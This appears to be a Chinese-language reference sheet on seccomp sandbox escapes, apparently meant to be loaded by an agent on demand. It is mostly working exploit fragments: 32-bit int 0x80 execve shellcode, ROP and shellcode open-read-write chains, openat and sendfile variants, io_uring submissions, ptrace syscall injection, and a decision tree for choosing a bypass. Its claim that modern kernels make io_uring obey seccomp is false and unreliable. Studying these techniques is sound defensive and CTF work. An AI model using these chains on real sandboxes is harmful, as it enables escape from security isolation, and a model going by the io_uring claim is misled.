# Seccomp 绕过 — 架构混淆、io_uring、允许的系统调用串链

> **加载判据**：当需要 seccomp 过滤器绕过技术时加载本文档。
## 1. SECCOMP 基础

### Seccomp 模式

| 模式 | 设置方式 | 行为 |
|---|---|---|
| 严格模式 | `prctl(PR_SET_SECCOMP, SECCOMP_MODE_STRICT)` | 仅允许 `read`、`write`、`exit`、`sigreturn` |
| 过滤模式（BPF） | `prctl(PR_SET_SECCOMP, SECCOMP_MODE_FILTER, prog)` | 自定义 BPF 程序逐个决定每个系统调用 |

### BPF 过滤器结构

```c
struct seccomp_data {
    int nr;           // 系统调用号
    __u32 arch;       // AUDIT_ARCH_X86_64、AUDIT_ARCH_I386 等
    __u64 instruction_pointer;
    __u64 args[6];    // 系统调用参数
};
```

### 读取 seccomp 规则

```bash
# 从二进制中转储 seccomp 过滤器
seccomp-tools dump ./binary

# 输出示例：
# line  CODE  JT JF K
# 0000: 0x20 00 00 00000004   A = arch
# 0001: 0x15 00 05 c000003e   if (A != ARCH_X86_64) goto 0007
# 0002: 0x20 00 00 00000000   A = sys_number
# 0003: 0x15 03 00 0000003b   if (A == execve) goto 0007  (KILL)
# 0004: 0x15 02 00 00000142   if (A == execveat) goto 0007 (KILL)
# 0005: 0x06 00 00 7fff0000   return ALLOW
```## 2. 架构混淆

**x86_64 进程可以用 `int 0x80` 调用 x86（32 位）系统调用。** 不同架构的系统调用号并不相同。

### 攻击场景

```
seccomp 过滤器：
  if arch != AUDIT_ARCH_X86_64 → KILL  （阻断 32 位）
  if nr == 59 (execve) → KILL
  else → ALLOW

绕过：该过滤器正确检查了 arch，不存在简单混淆问题。

有漏洞的过滤器：
  if nr == 59 (execve) → KILL      ← 只检查 x86_64 的系统调用号
  else → ALLOW
  （没有 arch 检查！）

绕过：
  用 int 0x80 调用 execve 的 32 位系统调用号（11，而不是 59）
  过滤器看到 nr=11，不匹配 59 → ALLOW → execve 被执行！
```

### x86 与 x86_64 系统调用号对照（关键差异）

| 系统调用 | x86_64 编号 | x86（32 位）编号 |
|---|---|---|
| read | 0 | 3 |
| write | 1 | 4 |
| open | 2 | 5 |
| execve | 59 | 11 |
| mmap | 9 | 90（旧）/ 192（mmap2） |
| mprotect | 10 | 125 |

### 利用代码

```nasm
; 从 64 位进程通过 int 0x80 执行 32 位 execve
; 注意：寄存器会被截断为 32 位
mov ebx, binsh_addr_low32    ; 参数 1：文件名（必须位于低 4GB）
xor ecx, ecx                 ; 参数 2：argv = NULL
xor edx, edx                 ; 参数 3：envp = NULL
mov eax, 11                  ; __NR_execve（32 位）
int 0x80                     ; 调用 32 位系统调用接口
```

**限制**：所有地址必须位于低 4GB（32 位可寻址范围）。可用 `mmap(addr, size, ..., MAP_32BIT, ...)`，或确保数据位于栈上（某些配置下栈可能也在 4GB 以下）。
## 3. ORW（OPEN-READ-WRITE）链

当 `execve` 被阻断但 `open`/`read`/`write` 被允许时：

### 基于 ROP 的 ORW

```python
# 构造 ROP 链：open("flag") → read(fd, buf, size) → write(1, buf, size)
rop = b""
# open("flag", O_RDONLY)
rop += p64(pop_rdi) + p64(flag_str_addr)
rop += p64(pop_rsi) + p64(0)  # O_RDONLY
rop += p64(pop_rax) + p64(2)  # SYS_open
rop += p64(syscall_ret)
# read(3, buf, 0x100) —— fd=3（第一个被打开的文件）
rop += p64(pop_rdi) + p64(3)
rop += p64(pop_rsi) + p64(buf_addr)
rop += p64(pop_rdx) + p64(0x100)
rop += p64(pop_rax) + p64(0)  # SYS_read
rop += p64(syscall_ret)
# write(1, buf, 0x100)
rop += p64(pop_rdi) + p64(1)  # stdout
rop += p64(pop_rsi) + p64(buf_addr)
rop += p64(pop_rdx) + p64(0x100)
rop += p64(pop_rax) + p64(1)  # SYS_write
rop += p64(syscall_ret)
```

### 基于 shellcode 的 ORW

```nasm
; open
lea rdi, [rip + flag_path]
xor rsi, rsi
mov rax, 2
syscall
; read
mov rdi, rax          ; open 返回的 fd
lea rsi, [rsp - 0x100]
mov rdx, 0x100
xor rax, rax
syscall
; write
mov rdi, 1
mov rdx, rax          ; 已读取的字节数
lea rsi, [rsp - 0x100]
mov rax, 1
syscall
flag_path: .ascii "flag\x00"
```

### 当 open 被阻断但 openat 被允许时

```python
# SYS_openat(AT_FDCWD, "flag", O_RDONLY)
# AT_FDCWD = -100 (0xffffffffffffff9c)
rop += p64(pop_rdi) + p64(0xFFFFFFFFFFFFFF9C)  # AT_FDCWD
rop += p64(pop_rsi) + p64(flag_str_addr)
rop += p64(pop_rdx) + p64(0)
rop += p64(pop_rax) + p64(257)  # SYS_openat
rop += p64(syscall_ret)
```## 4. io_uring 绕过

`io_uring` 是 Linux 的异步 I/O 接口（内核 ≥ 5.1）。io_uring 的操作由**内核工作线程**处理，这些线程可能绕过施加在调用线程上的 seccomp 过滤器。

### 原理

- seccomp 过滤器是按线程生效的
- io_uring 提交时会创建由 kworker 处理的内核工作任务
- kworker 线程可能不继承该 seccomp 过滤器（取决于内核版本）
- 已在内核 ≥ 5.12 中修复（`IORING_SETUP_R_DISABLED` 与 seccomp 传播）

### 攻击

```c
// 初始化 io_uring ring
struct io_uring ring;
io_uring_queue_init(8, &ring, 0);

// 提交 IORING_OP_OPENAT + IORING_OP_READ + IORING_OP_WRITE
// 这些操作在内核上下文中执行，绕过用户态 seccomp

struct io_uring_sqe *sqe = io_uring_get_sqe(&ring);
io_uring_prep_openat(sqe, AT_FDCWD, "/flag", O_RDONLY, 0);
sqe->user_data = 1;
io_uring_submit(&ring);
// ... 读取完成事件、提交 read、write 操作 ...
```

**状态**：现代内核已修复。io_uring 操作现在会遵循提交线程的 seccomp 策略。
## 5. 基于 PTRACE 的绕过

若 seccomp 允许 `ptrace` 系统调用：

```c
// 派生（fork）子进程（若允许 fork）
pid_t pid = fork();
if (pid == 0) {
    // 子进程：等待父进程 attach
    raise(SIGSTOP);
    execve("/bin/sh", NULL, NULL);  // 会被父进程拦截
} else {
    // 父进程：attach 到子进程
    ptrace(PTRACE_ATTACH, pid, NULL, NULL);
    waitpid(pid, NULL, 0);
    ptrace(PTRACE_CONT, pid, NULL, NULL);
    // 若子进程没有 seccomp，其 execve 可能成功
    // 或者：通过 PTRACE_POKETEXT 向子进程注入系统调用
}
```

### 通过 ptrace 注入

```c
// 把 syscall 指令写入子进程内存
ptrace(PTRACE_POKETEXT, pid, addr, syscall_bytes);
// 设置子进程寄存器
struct user_regs_struct regs;
ptrace(PTRACE_GETREGS, pid, NULL, &regs);
regs.rax = 59;  // execve
regs.rdi = binsh_addr;
regs.rsi = 0;
regs.rdx = 0;
regs.rip = addr;
ptrace(PTRACE_SETREGS, pid, NULL, &regs);
ptrace(PTRACE_CONT, pid, NULL, NULL);
```## 6. 允许系统调用的串链

用看似无害的允许系统调用拼出有用的原语：

| 允许的系统调用 | 原语 |
|---|---|
| `mmap` + `mprotect` | 分配 RWX 页 → 写入 shellcode → 跳转执行 |
| 仅 `mprotect` | 把已有页面变为可执行 |
| `sendfile` | `sendfile(stdout_fd, file_fd, NULL, size)` → 无需 read() 即可外带文件 |
| `splice` + `tee` | 在 fd 之间搬运数据，无需 read/write |
| `process_vm_readv` | 读取另一个进程的内存 |
| `prctl(PR_SET_NAME)` | 向内核可见的 comm 字段写入 16 字节 |
| `memfd_create` + `execveat` | 创建匿名文件 → 执行它（若两者都允许） |

### sendfile 版 ORW 替代方案

```python
# 若 read/write 被阻断但 sendfile 允许：
# 打开 flag 文件
rop += pop_rdi + flag_str + pop_rsi + p64(0) + pop_rax + p64(2) + syscall_ret
# sendfile(1, 3, NULL, 0x100)  — out_fd=stdout，in_fd=3
rop += pop_rdi + p64(1) + pop_rsi + p64(3) + pop_rdx + p64(0)
rop += pop_r10 + p64(0x100) + pop_rax + p64(40) + syscall_ret  # SYS_sendfile=40
```## 7. 命名空间与 SECCOMP 的相互作用

### 用 unshare 访问文件系统

若允许 `unshare`：

```c
// 创建新的挂载命名空间
unshare(CLONE_NEWNS);
// 挂载 procfs 或其他文件系统
mount("proc", "/proc", "proc", 0, NULL);
// 通过 /proc 访问此前不可用的文件
```

### 用户命名空间技巧

```c
// 创建用户命名空间（非特权）
unshare(CLONE_NEWUSER);
// 内部：UID 0（伪 root）
// 可挂载 FUSE、以不同方式访问 /proc
// 某些 seccomp 过滤器未考虑命名空间变化
```## 8. 返回值操纵

### SECCOMP_RET_ERRNO

某些过滤器返回 `SECCOMP_RET_ERRNO` 而非 `SECCOMP_RET_KILL`。此时系统调用失败，但进程继续运行。

```c
// 若过滤器对危险调用返回 ERRNO：
// 进程存活 → 尝试替代系统调用
// 例如：execve 返回 EPERM → 改用 execveat
// 或者：暴力枚举哪些系统调用被允许、被杀、返回 ERRNO
```

### SECCOMP_RET_TRACE

若过滤器使用 `SECCOMP_RET_TRACE`，跟踪者（ptrace 父进程）可在系统调用执行前修改其编号与参数。
## 9. 决策树

```
seccomp 过滤器已启用
├── 转储规则：seccomp-tools dump ./binary
├── 是否有架构检查？
│   ├── 否 → 架构混淆（用 int 0x80 调用 32 位系统调用）
│   └── 是 → 32 位绕过被封堵
├── 哪些被阻断？
│   ├── 仅 execve/execveat → ORW 链（open+read+write 或 openat+read+write）
│   ├── execve + open → openat？sendfile？io_uring？
│   ├── execve + open + openat → io_uring（若内核 < 5.12）？
│   └── 白名单模式（仅允许特定调用）？
│       ├── 允许 mmap + mprotect？ → 执行 shellcode
│       ├── 允许 sendfile？ → 无需 read/write 即可外带文件
│       ├── 允许 ptrace？ → 向子进程注入系统调用
│       └── 检查每种替代方案：splice、tee、process_vm_readv
├── 内核版本？
│   ├── < 5.1 → 没有 io_uring
│   ├── 5.1–5.11 → 可利用 io_uring 绕过
│   └── ≥ 5.12 → io_uring 已感知 seccomp
├── 能否 fork/clone？
│   ├── 可以 + 允许 ptrace → 向子进程注入系统调用
│   └── 不可以 → 只能做单进程逃逸
└── RET_KILL 还是 RET_ERRNO？
    ├── RET_KILL → 违规即进程终止（必须避开被阻断的调用）
    └── RET_ERRNO → 进程存活，可尝试替代系统调用
```
